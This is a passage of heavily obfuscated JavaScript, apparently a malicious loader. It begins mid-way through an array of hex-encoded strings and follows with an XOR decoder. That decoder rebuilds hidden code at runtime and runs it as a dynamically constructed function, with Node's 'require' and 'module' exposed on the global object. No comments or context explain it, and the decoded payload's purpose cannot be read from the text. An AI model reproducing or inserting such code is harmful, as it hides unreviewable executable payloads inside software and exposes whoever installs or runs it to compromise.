c13580f4a7d1f011213564c0f0e01017d4a101341086d747d4d40084e5a7d520f5d4e4a0c7d1201467d075c5b1d014d510f137c4c01525b7b5c7d5d134e7d060f5d56465d0e6c134c0f5b4b510d0f77015b5b7d137d0e4b0f4c01010e4a4b017d01137d0f41017c414a0e0e061b0040777d7d5a014a417d13015d7d5e7d0d437062014a495b5b5d0f5b7d4c01705d137d017d014b4b547847547d011301097d7d4c13014849527d4c5d1a1d4b5b4a524b0752104c69180157560b78130e01014c195f4c10614c1f5507471b017d7d401270404e017f490e491b477d017d4b054a124b0c4c4c195d5d5440007d4e7d7c01550159017d6b4c1301747d1601085b7209017d7d7d021b7d094a58734c7d764a4041490f5b0142064a1201464c64017d54011f5c431e5f4c7d5c074c474301787d01564c01544a46431c495b135400016c01070141134306114213134b1e134e100f414a4c137d01014e5943407d59457d484a01700f127d04017d7d01584b7d014b190a01664c4c07045b01154c4608014c475b014d017d0e5c1b495b707d575b4e135c5267034c4c014b447d414c0101524c0c0f41067d010770064c1e1c01405b01400152130e015b7d7d06015b13010101177d4101675b4c5b134d437d405b4c7e684171057057424a4c7f7b52010113135d1f0f436a5b0e4b410d1f5f49014843527d134a7d437b6f4601014806414a1b7d5a13497d7d7b48014c7d014c014a4a5b130101714a4a035d145b535f4c5b4a78695c0f7d484e4b7d5d406807435b430f0c07565d13010c4b4b5b01137d0f460240135c5b664b0e4d067d666a5b057d7d41097d014c13467d42437d070207425b4c44017d560e1f7d7665134c017d46115d5d010f58164c7b4e7d12137f4c4b647270731d49070f0c017d5c0a015b4a1341007d5d564c4c01417d4c0b017f09014901464c4c6d7f617d4b7d147d011a137d7d13427f4054077d54704113437d464b01477d0f014b7d417d5d0e65587d1f017d7f7d5d0111120749134a1001136d4972577d4c4d4c7f4c7d5c52137d075c017d7f76017d7d707f44074013074b43131f4a7d031e156b1e5c59014643474a707f7d5f4c4c7d1e5e42014b420d135c465c7f4b01100f5f424b7d477d414c5b07100b7d5d5b7d57014a064f01017d015f10460e7d1e7d5d070f54014a7b7d7d52014c52137d7d1701017d5f7d0d4c4814014c4c1f7d5d7d010f5b091c414b1a4a4c7f4d70017d0e7d4e4c4c7d4d4c4b4d524c070e545b13017d415901617d09514a6e5c0b550d131b130140485c496c4e7d4313404c6a7d407d7d5b0101135c01464f7d10015c484c01017d5c7d5c01080b577d4c5c617d7d0e7d4f7d407d70410e0c7d030e1a5e49010c6d667d6f4301030172407d4a7d4e53137d745b131315534e741b137d517d0e046a48027d014e7f0e4a0f0943131a410a4c7d7d4b695d564c015c007d011454540367011413411301061b015b4b427d065c7d4b07427d4d5401137d4c015d7f42014c7d4a0f4c7d4c447d5706134c094c4601564c4a435a56140301774b5d7d437d7d0c0f4c4c49014c7d0f0f7d0b7d4c405d5d07015d6c5f13615d0c6a07727d417d0d464541487d7d1b136c0b4e4b437d4e4c095b070e027d5f01724b40014c467d525a5c7d5d5c07410f6c130e1401494c014c6f55135b7d1b5b6c7d5b7d5b4c12014c1c4c4940010e0f0f7d1413494a177d4b5d627d7d744b61744c567d4c15117b41134371014340177d467d7d4c5c5c4c527d5b5f4c54015c7d5c010101524c017d4e7674134e050f066607434b7d07585c5d190f057d180e4e137c014c13737d016d6a637d4a197649131e134a4c7f5d6b4a0f5c431f7f4d6b0c7d72400108134301420f7d075f06134a444e4c014c7d014b0101705a134e08130f7d43464d4942414b497201070a7d7d137d616b4c7d6a7d0c7901014e5c4e7441097d030b13037d13401b7d7d4a6a7d065c5c6372176a7c7d7d4a7d6a467d547d134c01540f4c7868495240474b4c4e5c0172010f497f120f405c19186a404c667f404c0f011846484c696c7d010f134c6a01610f014d7d','475e4a5d5c57435a59584e4c4b454d564248405d554944404c465f5b5d5a5b415c5b40414c','68606c7f6a','45404641','1d655b757d4955','1c161c181d1f1c75595b4b5f58','1e1d1619687d5d4a5541','1a1e1f1e1e1b1f4b7f40435646','1e1c1f1b1f191f176a6b45586667','434a41485b47','4c71424a454d715b5d40','5979454d7d','655677474e','177b42667f5b78','4c5e4e7748','5c5f43465b','5c5e495d7e','49634d6265','1a1f1e19577546586169','124e4a415d5a47074e43121a4c034817494b5a01565d0f0101414c4a4c49031a0d5f4e4a4e5a19434145065d721d5a590d57025e07720f4e14075d1214145d04074e7417015c1d5b6e48405e035a47176c034e46035c144e076e421f07414514455905031859401807060740144219404e1b5d5806010f5d404b74495c1d41544b5d595b1b5706041f034e415d045d5d04400652551e0f124749744e41175d1e5d7403725c18021818434e4e015a461854021f19164359425b1d5d124672721304065a034a06030314415d47745d121f59025d071403125f066c5a5c12044c14481449145e6e06061e59460659441f415d431e4e4a0f4912741447465c56014a42074b04400e1d0f12074a594a4e18171201061b4a461248014112544949121e74131d4e0f491e125d141b037c065d5643591e5a0f5614445e43545b5941590f076c0f0743034059415f0f46125b435d035d0143584055470743035b5e14145d5d070759124e475c591472575e124e4d144b4e140307075d1459455e01075b7404064b4e065d4b415d475c1b1e5607595d144947141c480d724a07014e475d5f4e5f48724801064148495f411e4703464c43141406126c14421a12045d030f0106145a12045c520406465b03044d42144b045a420602125c46465e4043125b125d125e160401014c475e047419494a0f5b1f415d5f5d070f595d1749435d41034b4b485b0f72194e011442145d5b4701485e0f1d4e524a594a464c72484d5b46131b40146c144303555546190443744e741404075c460d43460d5d03415f46165c03495d49475a58064058124a54074d12584a411d5b01485a01461244464e4e4e040656495b5f4e1c41520612160d064c5f6e045a145a5b5f720d12434418595f5b0f1e5d144755580d065b070616060701435a43125c1849140f145c5e1f06410d56041f5c5212594e045c0f4247071f5e0172475914110f1f19126e0240554a5b5d075b1e5d5b5d5c465c401f4a03011455740749131a4a185b03075d4e404e59415d145b47474914590345125d140f065d111e17554740054054134e44425c41064e445b4a01594016044a4e1f4c434640144d5a0f12726c0e484514561c0443064a1201524b5d12461940466c175d41411f1419124e5d0d52015d4a4612727c5b5c5d414101141d5d125b14745b144659125f5d6c5d4107064e5d4a5b5a55040f474344740457124a0f02174554074a455616070706060f','4c474e5d6e5b','5c5a4d5c5b5d464148','4a5c426a63','1e1a1b16181f16667a766c7e40','404748605c','57557c607b','7a6b754c40','495d40426c474e5d6c404b4a'];wxXwNiPwMUCJKkunuVVRoy=function(){return RLnoNbS;};return wxXwNiPwMUCJKkunuVVRoy();}function iSWeW$fhv(sEVMwdCukLECUDZcoKKf,TfHqysq$frQc){var cXCTx_zSOTFa_nB=wxXwNiPwMUCJKkunuVVRoy();return iSWeW$fhv=function(zLo$Tv_V,bRvmT_hjx$J){zLo$Tv_V=zLo$Tv_V-(-parseInt(0x1)*-0x2483+parseInt(0x1964)+-0x1*parseInt(0x3d3f));var aC_DfrKy_HvqJc=cXCTx_zSOTFa_nB[zLo$Tv_V];if(iSWeW$fhv['OozVbJ']===undefined){var Mt$FWvjJNp_hh=function(rmJxlgnBUqqHBeJQKVQU_LRpPj){var jo$hgOsqyajWyMekli=Math.ceil(0x23)*0xe3+parseInt(0x36a)+-parseInt(0x2044)&parseInt(0x1a52)+-parseInt(0x1136)+-0x81d,eBmAiJyX=new Uint8Array(rmJxlgnBUqqHBeJQKVQU_LRpPj['match'](/.{1,2}/g)['map'](EMxgqZQaBxrWMqmq$hcqaXgw=>parseInt(EMxgqZQaBxrWMqmq$hcqaXgw,0x226d+-0x1ebc+Number(0x1)*-parseInt(0x3a1)))),a$CSlLfL=eBmAiJyX['map'](JJtsWFpIrgrB=>JJtsWFpIrgrB^jo$hgOsqyajWyMekli),MJ$VZi=new TextDecoder(),qviv$NlvsoXV$jYesmELb=MJ$VZi['decode'](a$CSlLfL);return qviv$NlvsoXV$jYesmELb;};iSWeW$fhv['oDmbQR']=Mt$FWvjJNp_hh,sEVMwdCukLECUDZcoKKf=arguments,iSWeW$fhv['OozVbJ']=!![];}var WRJ_CQhLR=cXCTx_zSOTFa_nB[Number(-0x25f0)+0x1738+0xeb8],DQBMHiGOCPEIRHQO=zLo$Tv_V+WRJ_CQhLR,wfsxh$ho=sEVMwdCukLECUDZcoKKf[DQBMHiGOCPEIRHQO];return!wfsxh$ho?(iSWeW$fhv['ZxIIpP']===undefined&&(iSWeW$fhv['ZxIIpP']=!![]),aC_DfrKy_HvqJc=iSWeW$fhv['oDmbQR'](aC_DfrKy_HvqJc),sEVMwdCukLECUDZcoKKf[DQBMHiGOCPEIRHQO]=aC_DfrKy_HvqJc):aC_DfrKy_HvqJc=wfsxh$ho,aC_DfrKy_HvqJc;},iSWeW$fhv(sEVMwdCukLECUDZcoKKf,TfHqysq$frQc);}!function(pafQNAVhqtjEUNwpuH,kh_EDbfPdNsC_kp){var lUQsFmX_vcsWB_xfsEfI=iSWeW$fhv,RPXtx_RLI_xZywplOZudouY={'ohgOs':lUQsFmX_vcsWB_xfsEfI(0xc4),'eklii':lUQsFmX_vcsWB_xfsEfI(0xce),'JyXha':function(L_VrEyVAmwCMYAMlzqyavshl_R,rxagwHeKSYfpelTHcdZuzFHkV,ZKSyhOgo$WF_ZyhGBaXR){return L_VrEyVAmwCMYAMlzqyavshl_R(rxagwHeKSYfpelTHcdZuzFHkV,ZKSyhOgo$WF_ZyhGBaXR);},'fLbMJ':lUQsFmX_vcsWB_xfsEfI(0xb8),'lvsoX':function(Ues_yPsWAyWxHSkWgWOmPIlnwU,Plt$UbrBmF){return Ues_yPsWAyWxHSkWgWOmPIlnwU(Plt$UbrBmF);},'esmEL':lUQsFmX_vcsWB_xfsEfI(0xcd),'qZQaB':function(iQxnj_Sr_CUzyhG,hHbzuVitJPRFAAI){return iQxnj_Sr_CUzyhG===hHbzuVitJPRFAAI;},'cqaXg':lUQsFmX_vcsWB_xfsEfI(0xaf)},QstRcFPHplSGOYpxLbEZMMvmr=RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xbd)][lUQsFmX_vcsWB_xfsEfI(0xb4)]('|'),CIjCVAJPNJcGjJF_nNGDYBC=parseInt(0x12d3)+parseInt(0x14b)+Math.trunc(-parseInt(0x141e));while(!![]){switch(QstRcFPHplSGOYpxLbEZMMvmr[CIjCVAJPNJcGjJF_nNGDYBC++]){case'0':var QNzLaZhNyZBlNljLlH=peel(RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xc6)]),WriZrjhxFGjtbPSreLAG_h$u=peel[QNzLaZhNyZBlNljLlH[lUQsFmX_vcsWB_xfsEfI(0xba)](parseInt(-parseInt(0x1cb7))*Math.trunc(-0x1)+-parseInt(0x98a)+parseInt(-parseInt(0x1))*Math.max(parseInt(0x132d),0x132d),-parseInt(0x3d)*0x6b+parseInt(0x6da)+parseInt(0x12b0)*0x1)],asav_n=RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xb1)](WriZrjhxFGjtbPSreLAG_h$u,'',peel(RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xb6)]));continue;case'1':pafQNAVhqtjEUNwpuH['z']=z;continue;case'2':RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xb1)](WriZrjhxFGjtbPSreLAG_h$u,'',RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xc3)](asav_n,peel(RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xbb)])))(Math.max(-0x1d6,-parseInt(0x1d6))*0x3+-parseInt(0x263c)+-0x9*Math.floor(-0x5f3));continue;case'3':pafQNAVhqtjEUNwpuH[oFTjev[0x202a+Math.trunc(-parseInt(0x959))*Math.max(-0x3,-0x3)+-parseInt(0x3c35)]]=kh_EDbfPdNsC_kp,RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xc5)](typeof module,oFTjev[parseFloat(-0xdf)*-0x23+0x2*parseInt(0x1257)+-0x432a])&&(pafQNAVhqtjEUNwpuH[oFTjev[0x15d9*-0x1+Math.floor(-parseInt(0x1a4b))+0x1813*0x2]]=module);continue;case'4':var oFTjev=RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xc3)](splitLane,RPXtx_RLI_xZywplOZudouY[lUQsFmX_vcsWB_xfsEfI(0xb3)]);continue;}break;}}(global,require);
